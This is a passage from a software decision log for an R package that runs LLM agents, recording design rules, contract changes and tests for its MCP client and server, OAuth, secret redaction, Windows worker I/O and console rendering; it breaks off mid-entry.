- Tests: test-auth-oauth.R "without httpuv and later the redirect is pasted, iss included" (+1),
  "a refused OAuth request is gptr_error_provider with its HTTP status" (+2).
  Evidence: progress/P18.md Task 2.

## D-162 - P19 cli backend: no mcp.serve_ensure call at child start (2026-10-06)
- Rule: the `inline` and `cli` backends share `backend_child_start()`, which does not call
  `mcp.serve_ensure`; P20's `request_params` hook (`pcli_hook_params()` -> `pcli_codex_ensure()`)
  binds gptr's MCP server to every codex session, children included, before each request (IC-58).
- Contract-visible: 04 section 7.0 still lists the `cli` backend (P19) as a consumer of
  `mcp.serve_ensure` (not amended); plan P19 Task 12 Step 3's P19 service names drop
  `mcp.serve_ensure`.
- Tests: test-cli-common.R "request_params ensures gptr's MCP server for a codex session, not for
  claude". Evidence: progress/P19.md Task 2.

## D-163 - P20 claude interrupt: the child's lines answer only the interrupt while it waits (2026-10-06)
- Rule: from the interrupt on, `pcli_stop_child()` routes a claude child's lines to its
  acknowledgement check (`state$route`, a field P05 owns, D-018 item 4). P05's route of an aborted
  turn ran `stream_over()` on the next line and killed the child (signal, 2 s grace, tree) before
  the CLI read the request, or, with output unread at the cancel, before `write_all()` wrote it (a
  pump reads output before it drains stdin). The aborted turn's P05 stream is let go without its own
  `aborted` event (the run settled in `run_abort()`), as P20 Task 9 assumed. The normaliser's
  acknowledgement check, now unreachable, goes.
- Contract-visible: none (03 section 8.3 "interrupt, then `kill_all()`" now holds with output
  pending).
- Tests: test-cli-claude.R "gptr_cancel() sends the interrupt control request, then kill_all()"
  (waits for unread output; `claude-hang.ndjson` pauses before its last line). Evidence:
  progress/infra.md Task CI-14.

## D-164 - P14 console: nothing printed while a tool executes; status line uses format_count/format_cost (2026-10-06)
- Rule: `console_foreground()` also requires `is.null(run_current())`: a run's events fired while a
  tool executes on the stack (a nested `peter$<tool>()` in the model's `r` code, P09 capturing)
  print nothing; nested calls stay in the outer result's `details$nested` (04 section 7.6, 7.14).
- Rule: `console_status_line()` uses P06's `format_count()`/`format_cost()` (moved unchanged from
  `session-budget.R` to `utils-tokens.R`, L0), so the unit follows the printed value (D-021).
- Contract-visible: none.
- Tests: test-console-render.R "a run's events while a tool executes print nothing (P09 captures
  that output)" (+3), "the status line names an unusual end and sums the usage rows" (+1).
  Evidence: progress/P14.md Task 2.

## D-165 - P18 MCP stdio client: stale era re-probed in the handshake; answers re-arm; cancel after unwind (2026-10-06)
- Rule: `R/mcp-client.R` differs from the plan literal (03 section 6.14, report 16 section 4.5):
  1. A stale cached era met by the handshake's `initialize` is probed again and not replayed (the
     plan replayed `initialize` on the now-modern connection and failed).
  2. Answering a legacy server request (elicitation waits for a person) re-arms the soft deadline,
     as progress does; the 10 x hard cap stays.
  3. Any unwind (interrupt, timeout, error) cancels from one `on.exit()`, not the plan's calling
     handler: an interrupt the pause menu resumes keeps the call (03 interrupt policy, G3), and
     `notifications/cancelled` is written once the pump has unwound (inside an outer pump P04 queues
     it for that pump).
  4. `mcp_ui()` is inlined in `mcp_elicit()` (the HTTP branches Task 4 deferred landed with Task 5,
     D-171).
  5. (2026-10-22) A probe left unanswered is not proof of the legacy era: its window opens before
     the first write, so it also holds the server's own start and, on Windows, the stdin writer's
     cold start (up to 5.24 s on hosted runners, D-246). A server that then refuses `initialize` has
     started, so it is probed once more in the probe window; the plan took the timeout as legacy, so
     a modern-only server that started slowly never connected. With `protocol: "modern"` nothing
     falls back, so its probe waits the request timeout.
- Contract-visible: none.
- Tests: test-mcp-client.R "a stale cached era is probed again once, in both directions, ..." (+6),
  "time spent answering a legacy server request does not time the call out" (+1), "an interrupt can
  be resumed (G3); ..." (+1, and waits for the cancel without pumping), "a modern server that
  answers the probe late is probed again after refusing initialize" (+3; its second probe has 2 s,
  and a ready writer's first ACK took at most 0.57 s, D-246) and "a forced modern server's probe
  waits as long as any request" (+3). "a modern stdio server is found by the probe, ..." asserts
  that no `initialize` is sent, so it probes for 30 s, the fixture's request timeout and 5.7 times
  the 5.24 s cold start, instead of 5 s. Evidence: progress/P18.md Task 4; progress/fixes.md Task
  CI-90.

## D-166 - P19 gptr_parallel(): the contract example's member name `plan` is an accessor (IC-71) (2026-10-06)
- Rule: member names equal to a session accessor are refused (IC-71); `plan` is one (04
  section 5.1), so 04 section 6.5's example `gptr_parallel(plan = peter(...), ...)` signals
  `gptr_error_invalid_argument`; the roxygen example and tests use `planner` (plan Task 10's skill
  example needs the same rename).
- Contract-visible: the member name of 04 section 6.5's example (not amended).
- Tests: test-subagent-team.R "gptr_parallel() returns a team of the members (contract 6.5
  example)". Evidence: progress/P19.md Task 3.

## D-167 - P18 MCP configuration: exact fields, safe mcp.json writes, untrusted precedence, failures (2026-10-06)
- Rule: `mcp_entry_norm()` reads entry fields with exact `[[` (the plan's `$` read Codex's
  `env_vars` as `env`, an unnamed env entry) and normalises `env` and `headers` once with
  `mcp_map_chr()`.
- Rule: `mcp_file_update()` never rewrites a gptr `mcp.json` that is not a JSON object:
  `gptr_error_workspace`, as P08's settings writer (the plan replaced it with only the new server);
  a blank file reads as empty; listings record a diagnostic.
- Rule: in an untrusted project gptr's user `mcp.json` wins a name collision with `.gptr/mcp.json`
  (03 section 6.14 "project when trusted"; the plan's order let the untrusted entry shadow it).
- Rule: with `server = NULL`, `gptr_mcp(tools = TRUE)` records one server's connection failure as a
  registry diagnostic and lists the others (the plan's refresh rule, now one loop); a named server's
  problem is raised.
- Rule: no `mcp_trusted()`/`mcp_setting()`: P17's `trust_ok()` and
  `setting_get("mcp.<field>", default =)` (Task 7 reads `mcp.budget` and `mcp.exposure` so);
  `local_mcp_home()` re-syncs the registry after the home and project are restored, so no test's
  servers stay registered.
- Contract-visible: `gptr_mcp_add()`/`gptr_mcp_remove()` signal `gptr_error_workspace` for that file
  (04 section 6.3 not amended).
- Tests: test-mcp-config.R "foreign configs are found under user_home() ..." (+1, Codex `env_vars`),
  "gptr_mcp_add() validates its arguments ..." (+4, broken, non-object and blank files), "gptr_mcp()
  lists servers ..." (+1, untrusted shadowing), "gptr_mcp(tools = TRUE) uses a fresh tool cache ..."
  (+2, a failing foreign server). Evidence: progress/P18.md Task 6.

## D-168 - P22 token bench: Task 11 re-baselines four rows it does not own (2026-10-06)
- Rule: exception to "a row is refreshed only by the plan that owns its fixture"
  (`dev/bench/README.md`): P22 Task 11's `--update` also re-records `ns02-mixed-model`,
  `ns03-pipe-steering` (P07), `ns04-system-one` (P13) and `ns07-script-history` (P15), whose
  baselines predate the IC-68 `shell` and `languages` lines of Tasks 5 and 9 (+85 o200k per request;
  `--check` failed `prefix 2,277 -> 2,362`, `2,511 -> 2,596`). Only `prefix`, `input_total` (+85 per
  request) and `est_*` (+70 per request) moved; `requests`, `output_total`, `image_tokens`,
  `catalog` and `facts` are unchanged.
- Contract-visible: none.
- Tests: token bench `run.R --check`. Evidence: progress/P22.md Task 11.

## D-169 - P16 the rewind note is its own `rewind` context block, not a second `workspace_changes` (2026-10-06)
- Rule: P07 renders one `context_block` record per name (`prompt_specs()`, IC-69 per-record
  override), so the plan's second `workspace_changes` record (order 101) shadowed P09's block;
  `builtin:checkpoints` registers `rewind` (placement `both`, order 101, budget 300), rendered once
  after a partial rewind as `<rewind since="turn k">` with the not-restored items (04 section 4.1.1:
  the kind name is the spec name).
- Contract-visible: 03 section 6.16's `<workspace_changes since=... reason="rewind">` becomes
  `<rewind since=...>` (not amended); P16 Task 7's block test expects the `rewind` tag.
- Tests: test-ckpt-rewind.R "builtin:checkpoints registers three checkpointers, ...", "a session's
  state is found by its shell ..." (block once); test-env-snapshot.R P09 block regression. Evidence:
  progress/P16.md Task 6.

## D-170 - P16 IC-41's in-run edit copy rows run with checkpoints off (2026-10-06)
- Rule: with `gptr.checkpoint = "on"` the objects checkpointer holds a by-reference pre-image of
  every value binding of the home during a mutating call (03 section 6.16), so the agent's in-place
  edit copies once (G7 row c04); the three IC-41 `in_run_edit` rows of test-copy-gateway.R test the
  gateway's capture and now set `options(gptr.checkpoint = 'off')`. The user's next edit after the
  run still copies nothing.
- Contract-visible: IC-41's in-run rows expect 0 copies only with checkpoints off (not amended).
- Tests: test-copy-gateway.R (3 in-run rows); test-copy-ckpt.R c04 rows. Evidence: progress/P16.md
  Task 6.

## D-171 - P18 MCP Streamable HTTP: the status marks a stale era; one credential check; JSON header values (2026-10-06)
- Rule: over HTTP a 400 or 404 answer to a request made under a cached era re-probes once, as D-165
  item 1's JSON-RPC codes do on stdio: P04 does not hand a non-2xx body to `on_fail`, so its code is
  never seen.
- Rule: `mcp_http_auth()` relies on `oauth_access()`'s resource-origin rule (04 section 11.8, IC-64)
  without a second handle-origin comparison; `mcp_http_auth_retry()` is inlined and the response
  callbacks live in `mcp_http_send()`; `Mcp-Param-*` values of numbers and logicals are their JSON
  text (`true`, `42`); an `x-mcp-header` that is not one header-token string drops the tool.
- Contract-visible: none.
- Tests: test-mcp-client.R "a stale cached era is probed again once, in both directions, over both
  transports" (+6), "modern HTTP requests carry the era headers; invalid x-mcp-header tools are
  dropped" (+4), "Streamable HTTP works in both eras: ..." (+2, a legacy session the server forgot
  is initialised again). Evidence: progress/P18.md Task 5.

## D-172 - P18 `peter$mcp`: closures immune to argument names; specs follow their server; setting exposure (2026-10-06)
- Rule: `mcp_member_closure()` calls its runner inlined, as P10's closures do (a tool argument named
  `tool`, `server`, `fm` or `label` shadowed the plan's closure variables).
- Rule: a tool spec keeps the server record it was built from; `mcp_sync()`'s re-read drops it when
  that record changed or is gone (the plan kept a removed server's direct tools in later tool
  arrays, and old risk levels after a `trusted` change). builtin:mcp's `session_start` also honours
  setting `mcp.exposure = "direct"`.
- Rule: every MCP signature (spec, `<mcp>` catalog, `gptr_mcp(tools = TRUE)`) names its arguments by
  `mcp_r_name()`, as the closure's formals (`mcp_signature()`; the plan showed raw property names).
- Rule: `mcp_invoke()` leaves the 4,000-token cap to the dispatcher (`output_tokens`); settings are
  read with `setting_get("mcp.<field>")` (D-167).
- Contract-visible: none.
- Tests: test-mcp-namespace.R "tool arguments named like ..." (+2), "signatures name the closure's
  formals ..." (+4), "tool specs follow their server ..." (+5), "setting mcp.exposure = \"direct\"
  ..." (+1). Evidence: progress/P18.md Task 7.

## D-173 - P18 `gptr_mcp_serve()`: builtin:mcp revokes server tokens at session shutdown (2026-10-06)
- Rule (IC-58; 04 7.18): builtin:mcp's one `session_shutdown` hook revokes the session's bearer
  tokens; the plan's per-token `hook_add()` closure held the session (and the token's value)
  strongly, so a served session was never collected and its token never lapsed. Token records hold
  their session weakly.
- Rule: `mcp_serve_token(session, tools)` also issues the user's token for the dedicated session;
  `target$envir` is the served environment itself; the plan's `mcp_token_new()`, `mcp_tokens_env()`,
  `mcp_serve_need()`, `mcp_serve_session()`, `mcp_snippet()`, `st$tools` and the snippets' `secret`
  attribute are not needed.
- Rule (04 6.3 "binds 127.0.0.1 on port"): a `port` other than the running socket's (opened by
  `mcp.serve_ensure`) is refused (`gptr_error_invalid_argument`); the plan returned the other port.
- Contract-visible: none.
- Tests: test-mcp-server.R "a session's token is revoked when the session shuts down (IC-58)" (+2),
  "gptr_mcp_serve() refuses a port other than the shared socket's" (+2).
  Evidence: progress/P18.md Task 9.

## D-174 - P24 secrets e2e: a key set inside `r` is registered at once; System 1 egress is redacted (2026-10-06)
- Rule (03 6.5 "Sources"): `eval_result()` (P09) registers the secret-like variables an evaluation
  changed (`secret_discover_env()`) before its output is formatted, so a key set and printed in one
  `r` call reaches no sink.
- Rule (03 6.5, `context` = provider egress): `s1_run()` (P13) passes the System 1 question and
  inputs through `redact(, "context")` before the cache keys and the request (classifier route and
  `ctx$decide()`).
- Plan test adapted to the real interfaces: the late secret and the MCP echo are calls of their own
  (P11: `r(secret:NAME)` allows a call only when its secret reads are its only flagged calls); the
  main run is a block of the bound document run by `gptr_source(doc, replay = "auto")`, the Rscript
  run is the bound document itself with `GPTR_REPLAY=auto` and copies its sidecar before exit (P15
  records no `peter()` nested in another sourced file, nor in replay mode); the MCP echo writes to
  stderr and the server is closed before its log is read; the worker's spec and result files are
  scanned in a mocked `worker_cleanup()`; each of these sinks must hold a marker or the file before
  its grep counts; the mock server starts before `local_project()`; empty files (processx fifos) are
  not scanned.
- Contract-visible: none (03 6.5 behaviour). Tests: test-secrets-e2e.R. Evidence: progress/P24.md
  Task 9.

## D-175 - P24 S-11 conformance: three run-time consumers of plugin records filled in (2026-10-06)
- Rule (04 10.2 row 25, 10.6): `ctx$secret(name)` calls service `secret.lookup` as `f(name, ctx)`;
  it returns the vault's handle, else that of the first value a `secret_source` record resolves,
  registered at once.
- Rule (04 10.6 `ctx$append_entry()` "<plugin>.<type>"): a tool's `execute()` runs with the ctx
  attributed to its record's source, as policies do (FIX-9); `ctx_with_source()` leaves a
  non-environment ctx alone.
- Rule (IC-31): `template_sync()` gives the winning `prompt_template` records that code registered
  (`res_foreign_recs()`) their commands, under the template's source and rank (group
  `templates:<source>`); file templates are unchanged.
- Plan test adapted: the frontend gets the piped session (P14 passes the call's session, `NULL`
  without one); the custom artifact kind needs its working copy directory (P23); a `peter()` call
  inside `test_that()` is located in the test file by its srcref, nested with no block, so the `qmd`
  format is used by a chunk of the knitted bound document.
- Contract-visible: 04 section 7.0 `secret.lookup` amended to `function(name, ctx = NULL)`. Open:
  provider credentials (`provider_credential()`, P05) do not consult plugin `secret_source` records
  (03 6.5). Tests: test-s11-conformance.R, test-skill-templates.R. Evidence: progress/P24.md
  Task 12.

## D-176 - P24 north-star: one skill preload under its canonical name; previews see the bound document (2026-10-06)
- Rule (IC-38; 04 6.1 `skills`): builtin:workspace's `skill_content` block is the one producer of
  `skills =` preloads, labelled by the canonical name `skill.body` returns; P08's
  `gateway_skill_blocks()` is removed and the gateway only calls `skill.body` per name, so an
  unknown or untrusted skill still stops the call (the preload reached the first message twice, as
  `single_cell`: P17 Task 4's open item).
- Rule (IC-68; `?gptr_prompt`, "what a new session would freeze now"): `prompt_doc(NULL)` asks
  `doc.site`, so a session-less composition has the `documents` section while `gptr_doc()` binds a
  document.
- Contract-visible: none.
- Tests: test-northstar.R "NS-10 ...", "the composed standard prompt ... (IC-68)";
  test-skill-discover.R "a new session carries the catalog in T1 and preloads skills = (e2e)".
  Evidence: progress/P24.md Task 11.

## D-177 - P19 a worker spec writes the registry and lazily loaded source files as references (2026-10-06)
- Rule (IC-69, IC-70): `save_rds()` of the worker spec and `worker_main()`'s `readRDS()` share
  `worker_refhook()`: a registry (class `gptr_registry_env`) and a source file holding a lazy-load
  promise are written as references and read back as the empty environment, so a closure that
  reaches the registry (an extension's API object, `gptr_register()`'s remover) ships none of its
  records; `worker_unserialisable()` stops at a registry too (in the worker such an API object is
  stale, as before). Installed with its source, a package keeps its source lines as such a promise,
  which reaches `the` (vault, out store); in the worker its functions describe by source position,
  while a user's source file holds its lines and ships with them. Every package function handed to
  callr (`worker_main`, `artifact_serve`) goes through `utils::removeSource()`, since callr keeps
  the source files of a body.
- Contract-visible: 04 section 7.0 `save_rds(object, file, compress = FALSE, refhook = NULL)`; IC-69
  "Workers inherit the registry" states the reference.
- Tests: test-subagent-worker.R "a registry is a reference ...", "a lazily loaded source file is a
  reference ...", "worker_main() goes to callr ..."; test-artifact-app.R "artifact_serve() goes to
  callr ..."; test-secrets-e2e.R "worker spec and result files ...". Evidence: progress/fixes.md
  FIX-10, progress/infra.md CI-17.

## D-178 - P24 INFRA-24 times the INFRA-nn acceptance tests, not every test of their files (2026-10-06)
- Rule (03 6.18 row 24, D-011): `infra-time.R` runs the 29 files of 03 6.18 with `NOT_CRAN=false`
  and fails on any failing test; the unchanged 60 s budget applies to the INFRA suite, the run's
  elapsed time less the blocks naming no INFRA-nn in files whose other blocks do
  (`infra_seconds()`); a file naming none (perm-gate, secrets-e2e, provider-fake, provider-message,
  agent-background) counts whole.
- Measured (M4 Max, load average 8-12): the whole files take 84-89 s after PERF-1 (83-88 s before);
  the INFRA tests 13.9-15.2 s.
- Contract-visible: none. Open: acceptance blocks whose names lack INFRA-nn are not timed
  (INFRA-12's report-02 loop checks but L22; offline checks of INFRA-13, -14 and -21); counting
  every report-02 oracle block too gives 25.1 s.
- Tests: dev/bench/tests/test-perf.R "the INFRA time leaves out only the untagged blocks of files
  that tag INFRA tests". Evidence: progress/P24.md Task P24-8.

## D-179 - WIN-1 Windows workers read stdin through R only while a request waits; the worker keeps R_ARCH (2026-10-07)
- Rule (contract 11.11, IC-60; P19 `R/subagent-worker.R`, P03 `R/auth-childenv.R`):
  1. processx cannot read a Windows child's stdin (a synchronous pipe): its first poll fails (system
     error 87), the next read waits for data and drops it, later polls see neither data nor EOF
     (hosted probe). On Windows `worker_io_open()` opens R's `file("stdin")`, `worker_io_poll()`
     reads one line of an R connection, waiting for it, and the watchdog polls only a processx
     connection: a Windows worker sees `cancel` and stdin EOF while a request waits for its reply, a
     dead parent through the 5 s pid check (or EOF in that wait). Unix unchanged.
  2. No deadlock with D-019 item 5's blocking parent write: the parent writes one small reply per
     request, while the worker waits for it in a read and writes nothing.
  3. The `worker` profile keeps `R_ARCH`: callr sets the child's variables in the parent while it
     starts the child, so a worker that was the session's first supervised child made processx look
     for its supervisor under `bin/` instead of `bin/x64/` ("no file found").
- Contract-visible: on Windows a `cancel` line or stdin EOF between requests is seen at the next
  request (11.11; gptr sends no `cancel`, a cancelled worker is killed); no section amended.
- Tests: test-subagent-worker.R "stdin on Windows is an R connection, read only while a request
  waits (WIN-1)" (`local_worker_io()` reads an overlapped pipe end on Windows); test-auth-childenv.R
  "the worker keeps R_ARCH, which processx reads while callr sets its variables (WIN-1)";
  test-secrets-e2e.R compares normalised paths. Evidence: progress/infra.md Task WIN-1.

## D-180 - WIN-2 Windows: kill_all() waits for what it signalled; processx polls no curl sockets (2026-10-07)
- Rule (IC-59, IC-60, contract 8.2; P04 `R/proc-supervise.R`, `R/http-reactor.R`, P23
  `R/artifact-app.R`):
  1. `kill_all()` waits at most 2 s (D-019 item 3's bound) until the process and every process its
     `kill_tree()` and marker kills signalled read as not running: Windows `TerminateProcess()` is
     asynchronous and processx reads the exit code at once, so a stopped artifact child read alive
     for about 0.3 s more (hosted probe). The artifact launcher's own wait after `kill_all()`
     (CI-13) goes: this wait covers it on every OS.
  2. On Windows the reactor gives `processx::poll()` the pipes only and waits at most 5 ms while a
     transfer is active; `curl::multi_run(timeout = 0)` still drives curl. processx 3.9.0 (same on
     its main branch) closes the socket pair it makes for a Windows poll over curl sockets but keeps
     the pair's handle values and its select flag: until a poll without curl sockets, every read of
     a pending pipe sends to the closed pair and fails with system error 10038 when no output is
     waiting (hosted probes 37672983832, 37674400273; no failure after transfers through this
     reactor), and every poll without curl sockets closes both values again (processx source; no
     probe broke another socket: 13 httpuv servers started after such a poll answered every
     request).
- Contract-visible: on Windows a reactor iteration polls the pipes only and checks curl at most 5 ms
  apart while a transfer is active; a stop returns up to 2 s later while killed processes exit; no
  section amended.
- Tests: test-proc-supervise.R "kill_all() returns once the processes it signalled stop running
  (WIN-2)"; test-http-reactor.R "on Windows one pump drives both without curl's sockets in
  processx::poll() (WIN-2)"; test-provider-registry.R "process_jsonl drives a real child through
  P04's process engine" checks the job row per event (D-019 item 5). Evidence: progress/infra.md
  Task WIN-2.

## D-181 - P08 preserve paired RStudio host resizing during tool restoration (2026-10-15)
- Rule: an interactive RStudio tool records the initial RSTUDIO_CONSOLE_WIDTH. On restoration,
  preserve the current width only if that host metric changed, is an integer10-10000, and exactly
  matches the current width option. This paired-metric heuristic recognizes the observed resize;
  it does not authenticate who changed the metric or option. Other options and unchanged, invalid,
  unmatched, noninteractive and non-RStudio widths restore.
- Contract-visible: no API change; console output follows the host resize already delivered while
  the tool runs. An explicitly fixed cli.width remains fixed. This narrow exception prevents
  restoration from rolling back the observed window resize. Unpaired tool option changes still
  restore; code that changes both the metric and matching width can satisfy the heuristic.
- Tests: all35 original test-eval-core cases plus success/error/interrupt/later-tool paired resize
  and ordinary/invalid/unmatched/nonhost controls;37 cases/286 assertions and two lints pass.
  Baseline has six failures confined to the new paired-resize case. Full connections and scoped
  caller/source/cleanup predicates pass. Fresh native production widening remains pending.
  Evidence: eval-host-width-1f9c189-source-only-v2/ACTUAL-ACCEPTANCE.json (9be1b1ed) and the
  actual14-row native eval_open/eval_restore trace; coordinator records remain in
  dev/TESTING_PLAN.md.

## D-182 - Exported examples omit envir = new.env() when no agent code runs (2026-10-15)
- Rule (contract section 6): examples still use `gptr_fake_provider()` and `tempfile()`, but drop
  `envir = new.env()` where the fake only returns text or a typed decision, so no R tool runs.
  Examples whose fake runs R code keep a private environment.
- Contract-visible: no API change; shorter examples. Section 6 is not amended.
- Tests: `R CMD check --as-cran` runs all 59 example pages offline with 0 problems and no global
  objects; dev/release check-examples and check-docs report 0 problems. Evidence: TESTING_PLAN.md
  current checkpoint.

## D-183 - P26 IDE terminal tabs are terminals; !code completion everywhere (2026-10-16)
- Rule: `front_end()` counts inherited `RSTUDIO=1`/`POSITRON=1` only for an interactive R whose
  stdin is not a tty (`stdin_tty()`); `.Platform$GUI` checks are unchanged. The REPL's `!`
  word-break gate drops its `front_end()` term (cledit + tty suffice).
- Rule: the REPL reader calls `gptr_readline(prompt, rl)` with `rl = structure(readline, gptr =
  TRUE)` built at run time (not a namespace object: R CMD check flags namespace closures whose
  body calls `.Internal`; run-time also keeps IRkernel's `readline`). Other prompts keep
  `readline()`. Mocks of `gptr_readline` that feed the REPL take `...`.
- Contract-visible: 04 section 7.1 rows (`gptr_readline(prompt, read)`, `stdin_tty()`,
  `front_end()`); 03 sections 6.2 and 6.17 (REPL completion bullet); `?peter`, console vignette.
- Tests: test-console-completion.R (IDE terminal tab bang; reader readline copy; IDE consoles as
  tty = FALSE); test-utils-options.R (IDE terminal tab front end). Evidence: progress/P26.md Task 1.

## D-184 - P26 Pasted blocks are one message; stale input never answers a question (2026-10-16)
- Rule: on a macOS terminal (`is_macos()` and `console_readline_tty()`, the Task 1 gate, now
  shared) the lines waiting on fd 0 join a prompt, slash or `!code` line, then one `... ` read.
  The fd-0 reader `console_typed_lines(rd)` (shared with Task 3) does one `conn_read_chars()` per
  50 ms poll; `rd$fd` is reopened after an end of input and never closed; an error reads nothing.
- Rule: `readline_answer()` re-reads an answer that arrived within 0.1 s (at most 100 reads) for
  `ui_console_read()`, `console_ask()` and `gptr_confirm()`, so scripted drivers answer >= 0.1 s
  after a prompt. `gptr_readline()` times reads in `the$readline_secs` and prints a prompt over
  200 bytes whole before `> ` (moved from Task 6). A fence is R only for an `r`, `R`, `{r...}` or
  empty info string.
- Contract-visible: 04 section 7.1 (`gptr_readline`, `readline_answer`, `gptr_confirm`), IC-75;
  03 section 2.2 rule 5, section 6.17; `?peter`, console vignette.
- Tests: test-console-repl.R (paste, fences, fd-0 reader, acceptance, macOS pty child),
  test-utils-options.R, test-console-ui.R, test-console-interrupt.R. Evidence: progress/P26.md
  Task 2.

## D-185 - P26 Typed lines steer the running agent (type_ahead setting) (2026-10-16)
- Rule: `console_send()` runs the reactor task `console_typed()` when `repl_terminal(rs)` (not
  `.stdin`, not Windows, interactive, `stdin_tty()`; no `front_end()` term). It reads only while
  a run of the call has a session, with the IC-75 reader `console_typed_lines(rd, 0L)` (new
  `wait`: the first poll's, default 50). `/`/`!` lines wait in `rd$typed` for the next prompt (an
  interrupt drops and lists them); the rest of a batch is one `policy_enqueue(..., source =
  "repl")` as the new setting `type_ahead` says. Notices show the text.
- Plan correction: IDE consoles are abort-only (`console_menu_available()`), so `?peter` and
  `/help` say typed lines there wait for the next input, not that the pause menu steers.
- Contract-visible: 04 sections 10.4 (`input`), 11.2 (`type_ahead`), IC-49, IC-76; 03 sections
  6.2, 6.17; report 18 Verification log row 50; `?peter`, `/help`, both vignettes.
- Tests: test-console-typing.R (10 blocks, pty child), test-gptr-config.R (key set),
  test-console-repl.R (macOS pty: typed-ahead lines now steer). Evidence: progress/P26.md Task 3.
- Review fixes (2026-10-17): a console question first routes the lines waiting on fd 0
  (`console_before_message(kind = "prompt")` calls `console_typed()`), so a line typed during a tool
  directly before an approval steers; a run aborted at a question drops held lines like an
  interrupt; lines continuing an incomplete held `!code` line are held with it (`typed_code_open()`,
  across batches); `/help` says "not Windows".

## D-186 - P26 Console margin, block spacing, waiting row, Markdown and highlighting (2026-10-16)
- Rule (03 section 6.17; 04 section 7.14 unchanged): where the console renderer is active
  (`console_pad()`: `verbosity() >= 2L && cli::is_dynamic_tty()`, so `capture.output()` of an
  interactive call captures the layout too) rendered text, the waiting row, prompts, tool and
  artifact lines and gptr notices (`console_notice()`, `gptr_inform()` display, word-wrapped, also
  outside a run) keep a two-column margin, content width `width - 4`; nested lists keep their
  indentation, pipe tables are aligned (verbatim when malformed or too wide) and a reply's leading,
  trailing and repeated blank lines collapse. Rscript (verbosity 1), knitr, jsonl and tests
  (verbosity 0), pipes and Jupyter keep the plain layout (no margin, block gaps, table alignment or
  notice wrapping); `NO_COLOR` removes colours and styles only, the layout stays (amends the plan's
  plain list).
- Blocks: `console_gap()` writes one blank line when the block kind changes (text, tool, notice,
  prompt, waiting row, status, and after the status line) and between two prompts, on finished lines
  only; a block replacing a cleared waiting row writes none. The spinner's rgui per-cycle LF
  (6501a64) is deleted: the gap before a waiting row gives R.app the fresh stdout line of that
  colour fix.
- Waiting row: margin; `\r\033[K` when `cli::is_ansi_tty()` (the cursor stays after the text there),
  spaces elsewhere; an LF follows a clear only on rgui.
  `console_before_message(runs = NULL, kind = "notice")` ends partial lines, clears rows keeping
  tasks and opens a block of `kind`; the launch boundary passes `kind = NULL` (replaces `newline`,
  so no block opens); `ui_console_permission/select/input` start with it (`kind = "prompt"`);
  `console_on_permission` and its hook are deleted; `console_on_tool_end` restarts the spinner (no
  progress line) while the request is pending; any rendered output, a style alone too, stops the
  spinner.
- Markdown: italic `*x*` at token edges only (no `_x_`, strikethrough or bare-URL underline), dim
  `](url)`, `> ` and `-` rules (no box drawing, Task 5), H1 bold underlined, H2-H6 bold. Code per
  line (Task 5 redraws streamed lines): R lines that parse through `cli::code_highlight()`, other R
  and known languages through `code_light()` (cli's default Solarized accents), unknown languages
  verbatim.
- Contract-visible: console display only; internal `gptr_message_write(margin =)`; tests pin
  `cli.ansi = FALSE` (setup.R).
- Tests: test-console-render.R (4-mode invariance, plain guard at verbosity 0 and 1, margin incl.
  NO_COLOR, blank lines, continuation after reset_line, tables, styles, highlighting, UI partial
  line, block spacing incl. rgui), -wait (5), -process-launch (LF only rgui; 4 oracles),
  -spinner-width (ANSI), -spinner-gui (rgui CR-only frames; 1 oracle removed), -notice (wrap keeping
  indentation, NO_COLOR, plain contexts; 2 oracles). Evidence: progress/P26.md Task 4.
- Review fixes (2026-10-17): italic only when one token opens and closes it (an unmatched `*`
  prints); no LF after a cleared row in R GUIs either (two blank rows at notices, prompts and
  launches; the block gap gives R.app its stdout line; native check open); inside an evaluation
  `console_pad()` is the margin recorded at `eval_open()` (`.gptr_console_pad`), so prompts, gaps
  and notices drawn during a tool keep the layout; the pause menu's prompts get the margin; the
  plan's "(typing stays visible)" does not hold: a redraw overwrites a partial typed line's echo
  (IC-76 Limits).

## D-187 - P26 Code blocks and tool calls as Markdown fences (2026-10-16)
- Rule (03 section 6.17; 04 section 7.14 unchanged; deviates from P14's `console_symbols()`, fence
  code and NS-1 tool line): `console_symbols()` loses `bar`, `top`, `bottom`, `result`; console
  output draws no U+2500-U+257F or U+23BF character.
- Fences, every mode: fence lines as written (dim when styled), body verbatim and unwrapped, every
  fenced line de-indented by the opener's indentation (CommonMark; before, a fence indented 4+
  spaces under a list item never closed and swallowed the reply). In the margin (D-186) fenced
  characters print as they arrive; a line without a TAB (nchar() gives it no width) that filled one
  content row is redrawn styled (`\r` + margin); a line broken by other output is printed whole
  again; elsewhere lines print when complete.
- Tool calls: `  * r  <code>` when the line fits; else `  * r` and a `doc_rmd_fence()` fence (moved
  to `utils-text.R`, L0; callers keep the name) of at most 20 code lines highlighted as one block,
  never cut, then a dim `(+N more lines)`; info string `r` only for `r` and `*__r` (also in `?`);
  inputs without `code` stay one trimmed line. Result lines: four spaces; an error shows
  `details$error` before the result text.
- Approval: the plan's "first line names the tool only" is not applied: IC-53 item 8 (04 ranks above
  the plan) keeps the first line and `+N more lines`, and MCP-served and nested calls print no tool
  line above the prompt (verbosity 1 only a one-line one). The first line is cut to the console
  width (minus the margin) before `+N more lines` instead of at 72 characters, so it no longer
  wraps. `?` shows the request lines as a plain fence (no SGR, also the RStudio dialog), at most 40
  lines, the cap line outside.
- Contract-visible: console display only. Integration (2026-10-17): IC-53 item 8, the 04
  `builtin_ui` row and 03 section 6.8.3 now describe this prompt (who asks, the tool and the first
  line cut to the console width before `(+N more lines)`, flagged calls); the plan's tool-only first
  line stays unapplied. Since D-192 a call served to a CLI route in a live run also prints its tool
  line above its prompt, so there too the prompt repeats the call's first line, as on the API
  routes.
- Tests: test-console-fences.R (frame oracles of 12 blocks to Markdown; UTF-8 copy and parse,
  list-indented fences per split, tool fences and info string, error line), -render (4-mode
  invariance incl. a list-indented fence, streaming redraw, TAB line, broken line; 7 oracles incl.
  margin screen model), -ui (prompt fit, `?` fence). Evidence: progress/P26.md Task 5.
- Cheat-sheet review (2026-10-23, P28 console-2; amends the approval's one line): a request whose
  input has a `path` and no `code` shows the change it asks for under the call line, from its input
  alone (the file is never read): at most 12 rows at column 4 in the result diff's style
  (`console_diff_rows()`, which the result's diff now uses too), `-` rows of each edit's old text,
  `+` rows of its new text and of a write's content, `@@` between edits, a patch envelope as its own
  lines, another tool's other fields as JSON, then `(+N more lines; ? shows more)`. `?` shows at
  most 40 such rows and names the path in its first row
  (`gptr wants to use edit on R/io.R (level 2)`), which the RStudio dialog needs. Before, an edit's
